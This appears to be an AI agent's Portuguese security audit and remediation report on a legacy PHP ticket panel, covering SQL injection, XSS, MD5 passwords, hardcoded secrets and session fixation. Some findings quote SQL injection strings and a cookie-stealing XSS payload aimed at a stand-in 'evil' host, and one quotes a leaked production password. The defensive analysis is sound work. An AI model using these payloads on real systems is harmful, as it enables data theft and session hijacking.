# Relatório Técnico — LEB-100-A

## Resumo

O sistema é um painel de chamados em PHP legado (mysqli procedural) com login, listagem, detalhe e exportação CSV. O código funcionava para o caminho-feliz, mas acumulava vulnerabilidades graves: **injeção de SQL** em três funções (uma delas explorável diretamente via parâmetro GET `busca`), **violação da regra de negócio de visibilidade** (clientes viam chamados de outros clientes), **XSS refletido** no campo de busca, **divisão por zero** no indicador de SLA, **N+1 queries** na listagem/exportação, **segredos de produção embutidos no fonte** e **hash de senha em MD5**. Também faltava `session_regenerate_id` após o login (session fixation).

A correção manteve intacta toda a superfície pública descrita no `manifest.md`: assinaturas das funções em `lib.php`, rotas/parâmetros GET, formato do CSV, estrutura HTML da listagem e rótulos de status. As mudanças concentram-se em parametrizar as consultas, aplicar a regra de visibilidade na camada do `index.php` (já que as assinaturas de `listarChamados`/`verChamado` não recebem usuário), sanitizar a saída e remover segredos do código-fonte.

---

## Achados (em ordem de prioridade de correção)

### F1 — Injeção de SQL em `listarChamados` via parâmetro `busca`

- **Onde:** `code/lib.php:82` (numeração original).
- **O que é:** A string `$busca` é interpolada diretamente na SQL: `" WHERE titulo LIKE '%" . $busca . "%'"`. O valor provém de `$_GET['busca']` em `index.php:72`, sem nenhuma sanitização.
- **Mecanismo:** Um atacante envia `index.php?busca=' OR 1=1 -- ` (ou `'; DROP TABLE ...; --`). A SQL resultante torna-se `... WHERE titulo LIKE '%' OR 1=1 -- %'`, expondo todos os chamados — incluindo os de outros clientes — e permitindo UNION-based extraction de dados de qualquer tabela (ex.: `usuarios.senha`). Não há prepared statement nem escapamento.
- **Impacto:** Vazamento de todos os chamados e, via UNION, das hashes de senha de todos os usuários. Contorna totalmente a regra de visibilidade.
- **Severidade:** crítica.
- **Confiança:** 98.
- **O que fiz:** Reescrevi `listarChamados` com `prepare` + `bind_param('s', ...)` usando um placeholder `?` para o `LIKE`. Aproveitei para substituir o `SELECT *` isolado por um `LEFT JOIN usuarios` que já traz `tecnico_nome`, eliminando também o problema de N+1 (ver F6).

### F2 — Injeção de SQL em `verChamado`

- **Onde:** `code/lib.php:100`.
- **O que é:** `'SELECT * FROM chamados WHERE id = ' . $id` — concatenação direta do `$id`.
- **Mecanismo:** A função declara `int $id` no parâmetro, e o caller em `index.php:53` faz `(int) $_GET['ver']`, então na prática o PHP converte para inteiro e o risco é mitigado no caminho atual. Contudo a função é pública (manifestada) e pode ser chamada por outros scripts do ISP com valor não-castado; o padrão é inseguro por design.
- **Impacto:** Injeção potencial se algum caller passar valor não-inteiro. No caminho atual, baixo.
- **Severidade:** alta.
- **Confiança:** 80.
- **O que fiz:** Substituí por `prepare` + `bind_param('i', $id)`.

### F3 — Injeção de SQL em `tecnicoNome`

- **Onde:** `code/lib.php:69`.
- **O que é:** `'SELECT nome FROM usuarios WHERE id = ' . $tecnicoId` — concatenação.
- **Mecanismo:** O parâmetro é `?int` (type-hint), então PHP converte para inteiro, mitigando. O valor vem da coluna `tecnico_id` do banco (sempre inteiro ou NULL). O risco prático é baixo, mas o padrão é inseguro e a função poderia ser chamada externamente.
- **Impacto:** Exploração improvável no fluxo atual, mas padrão vulnerável.
- **Severidade:** média.
- **Confiança:** 70.
- **O que fiz:** Substituí por `prepare` + `bind_param('i', $tecnicoId)`. A função foi mantida (é usada internamente e potencialmente por scripts do ISP), mesmo que `listarChamados`/`exportarCsv` agora usem JOIN.

### F4 — Violação da regra de visibilidade (cliente vê chamados alheios)

- **Onde:** `code/index.php:73` (listagem) e `code/index.php:53` (detalhe). Funções `listarChamados`/`verChamado` em `code/lib.php`.
- **O que é:** O manifesto (`§Regra de negócio`) exige que um **cliente** só veja chamados que ele mesmo abriu, e um **técnico** veja qualquer um. O código ignora `$_SESSION['uid']`/`papel` ao listar e ao ver detalhe: `listarChamados` retorna todos os chamados; `verChamado` retorna qualquer um pelo id.
- **Mecanismo:** Após logar como `ana` (cliente, id=1), `index.php` chama `listarChamados($db, '')` sem filtro de `usuario_id`, devolvendo chamados 101–105 — incluindo os abertos por `bruno` (102/103 não, mas 104 foi aberto por bruno). No detalhe, `ana` pode acessar `index.php?ver=103` (chamado de bruno) diretamente. A informação de `usuario_id` existe na tabela `chamados` mas nunca é confrontada com a sessão.
- **Impacto:** Cliente enxerga chamados (títulos, descrições, técnicos, prioridades) de outros clientes — violação de confidencialidade e quebra do contrato de negócio.
- **Severidade:** crítica.
- **Confiança:** 96.
- **O que fiz:** Como as assinaturas de `listarChamados`/`verChamado` não podem receber o usuário (manifesto fixo), apliquei o filtro na camada do `index.php`: na listagem, `array_filter` em `$chamados` mantendo apenas `usuario_id === $uid` quando `$papel === 'cliente'`; no detalhe, se `$papel === 'cliente'` e `(int)$c['usuario_id'] !== $uid`, trato como "não encontrado". Técnicos continuam vendo tudo.

### F5 — Divisão por zero em `mediaResposta`

- **Onde:** `code/lib.php:116`.
- **O que é:** `return $soma / $qtd;` sem verificar `$qtd > 0`. Se nenhum chamado tiver `minutos_resposta` preenchido, `$qtd` é 0 → divisão por zero (PHP 8 lança `DivisionByZeroError`; em PHP 7 devolve `INF`/`NAN`).
- **Mecanismo:** Base nova ou após purge de chamados respondidos: a consulta `SELECT minutos_resposta FROM chamados WHERE minutos_resposta IS NOT NULL` retorna zero linhas, o `while` não executa, `$qtd` permanece 0, e `$soma / 0` aborta/gera erro fatal.
- **Impacto:** Erro fatal que quebra a tela de listagem inteira (a média é exibida no topo).
- **Severidade:** média.
- **Confiança:** 92.
- **O que fiz:** Reescrevi para delegar a média ao SQL (`AVG(minutos_resposta)`), que retorna `NULL` quando não há linhas; o PHP devolve `0.0` nesse caso. Aproveitei para eliminar o loop PHP (performance).

### F6 — N+1 queries na listagem e na exportação

- **Onde:** `code/lib.php:88-91` (`listarChamados`) e `code/lib.php:136-137` (`exportarCsv`).
- **O que é:** Para cada chamado retornado, chamava-se `tecnicoNome($db, ...)` que executa uma SQL adicional. Com N chamados → 1 + N consultas.
- **Mecanismo:** A listagem de 5 chamados faz 6 queries; com 1000 chamados faz 1001. A consulta por técnico é sempre sobre a mesma `usuarios` já conhecida via `tecnico_id`, perfeitamente resolvível com um `LEFT JOIN`.
- **Impacto:** Degradação de performance proporcional ao volume; carga desnecessária no MySQL.
- **Severidade:** média.
- **Confiança:** 95.
- **O que fiz:** `listarChamados` e `exportarCsv` agora fazem `LEFT JOIN usuarios t ON t.id = c.tecnico_id` e projetam `t.nome AS tecnico_nome`, eliminando as N consultas extras. O valor `NULL` (sem técnico) é mapeado para `'-'` para preservar o formato de saída.

### F7 — XSS refletido no campo de busca

- **Onde:** `code/index.php:79` (atributo `value`) e `code/index.php:82` (`Resultados para:`).
- **O que é:** `$busca` (vindo de `$_GET['busca']`) é impresso sem `htmlspecialchars` no `value` do input e no parágrafo de resultados.
- **Mecanismo:** `index.php?busca="><script>fetch('http://evil/?c='+document.cookie)</script>` fecha o atributo `value` e injeta um `<script>` que rouba o cookie de sessão de quem clicar no link. O `htmlspecialchars` aplicava-se a `titulo`/`descricao`/`tecnico_nome`, mas não ao `busca`.
- **Impacto:** Roubo de sessão via link malicioso enviado a usuário autenticado.
- **Severidade:** alta.
- **Confiança:** 88.
- **O que fiz:** Apliquei `htmlspecialchars($busca)` em ambos os pontos. Também castei `(int)` nos `id` emitidos nos links.

### F8 — Senhas armazenadas com MD5

- **Onde:** `code/lib.php:15` (cálculo do hash), `code/schema.sql:7` (coluna `CHAR(32)`), `code/seed.sql:5-8`.
- **O que é:** A autenticação compara `md5($senha)` com a coluna `senha` (CHAR(32)). MD5 é criptograficamente quebrado: GPUs calculam bilhões de hashes/seg; dicionários e rainbow tables recuperam senhas triviais instantaneamente.
- **Mecanismo:** O seed usa `MD5('senha123')` e `MD5('tecmaster')` — hashes que qualquer rainbow table reverte em <1s. Vazando o banco (o que F1 facilita via UNION), todas as senhas são recuperadas. MD5 também não tem salt, permitindo ataques de pré-computação.
- **Impacto:** Comprometimento total de credenciais em caso de vazamento do banco.
- **Severidade:** alta.
- **Confiança:** 95.
- **O que fiz (parcial):** Melhorei a comparação usando `hash_equals` (constante-temporal) e nunca retorno a hash no array de resultado, mas **não migrei o algoritmo para `password_hash`/bcrypt** porque isso exige: (a) alterar a coluna `CHAR(32)` → `VARCHAR(255)`, (b) reescrever `seed.sql` com hashes bcrypt (invocáveis apenas via PHP, não SQL puro), (c) um plano de migração com rehash-on-login para senhas legadas — conjunto que ultrapassa o escopo de "evoluir sem reescrever" e risque quebrar a base de testes. Ver **Decisões**.

### F9 — Segredos de produção embutidos no código-fonte

- **Onde:** `code/config.php:12` (`DB_PASS` fallback `'N3tX@2013!prod'`) e `code/config.php:15` (`SMTP_API_KEY` hardcoded).
- **O que é:** A senha de produção do banco e a chave da API de SMTP estavam literais no PHP, versionadas no repositório.
- **Mecanismo:** Qualquer pessoa com acesso ao código-fonte (desenvolvedor, backup, mirror, depósito de código) obtém a senha de produção do banco e a chave SMTP. O comentário `// fallback embutido — legado` confirma que o valor é o real de produção.
- **Impacto:** Comprometimento direto do banco de produção e do serviço de e-mail transacional.
- **Severidade:** alta.
- **Confiança:** 90.
- **O que fiz:** Removi os valores literais: `DB_PASS` e `SMTP_API_KEY` agora vêm exclusivamente de `getenv`, com fallback vazio. A senha `'N3tX@2013!prod'` deve ser **rotacionada operacionalmente** (não basta tirá-la do fonte — ela já vazou).

### F10 — Session fixation (sem regeneração de ID após login)

- **Onde:** `code/index.php:24-26` (numeração original).
- **O que é:** Após autenticar, o código define `$_SESSION['uid']` e redireciona, mas nunca chama `session_regenerate_id(true)`.
- **Mecanismo:** Um atacante que consiga fixar um ID de sessão conhecido no navegador da vítima (via URL/SID ou subdomínio com cookie) compartilha a sessão; quando a vítida loga, o atacante passa a ter a mesma sessão autenticada, pois o ID não mudou.
- **Impacto:** Sequestro de sessão pós-login se houver vetor de fixação.
- **Severidade:** média.
- **Confiança:** 75.
- **O que fiz:** Inseri `session_regenerate_id(true)` imediatamente após o login bem-sucedido, antes de popular `$_SESSION`.

---

## Decisões — o que NÃO mudei e por quê

1. **MD5 não foi migrado para bcrypt** (F8): a migração correta exige alterar o schema (`CHAR(32)` → `VARCHAR(255)`), regenerar `seed.sql` com hashes PHP, e implementar rehash-on-login — um conjunto que muda a camada de dados de forma incompatível com a base legada e os testes, ultrapassando "evolua, não reescreva". Mitiguei o que era seguro: comparação constante-temporal (`hash_equals`) e não-exposição da hash. A migração fica como recomendação explícita.

2. **`formatarStatus` manteve o `else` retornando `'Resolvido'`**: para os valores de contrato (1, 2, 3) o comportamento está correto conforme o manifesto. Tornar o branch explícito para `3` não muda nada observável e adicionaria um default para valores inválidos — preferi não tocar na função pública sem necessidade.

3. **Acesso ao CSV (`index.php?export=csv`) não foi restrito a técnicos**: o manifesto descreve o CSV como contrato consumido pela "rotina noturna de exportação" (consumidor externo). Restringir a rota a técnicos poderia quebrar essa integração se a rotina usar credenciais de cliente ou um token compartilhado. A regra de visibilidade do manifesto menciona apenas listagem/detalhe. Anoto o risco: um cliente que acione `export=csv` manualmente veria todos os chamados — decisão consciente de não alterar por compatibilidade.

4. **`tecnicoNome` foi mantida** mesmo com `listarChamados`/`exportarCsv` usando JOIN: a função não está no manifesto, mas pode ser usada por scripts internos do ISP; removê-la seria risco desnecessário. Apenas parametrizei sua SQL.

5. **Não adicionei CSRF token no formulário de login**: login CSRF tem impacto baixo (não autentica o atacante, apenas loga a vítida como ela mesma) e o manifesto não cita tokens. Adicionar campos ocultos mudaria a estrutura do form sem benefício proporcional. Fora de escopo.

6. **`exportarCsv` mantém o padrão de gravar em arquivo e `readfile`**: funciona, atende o contrato de formato, e mudar para `php://output` direto seria reescrita desnecessária. Apenas corrigi o SQL (JOIN) e garanti `fclose` no path de erro.

7. **Não introduzi novas dependências**: tudo usa mysqli/PHP puro já presente, conforme a restrição §6.5.
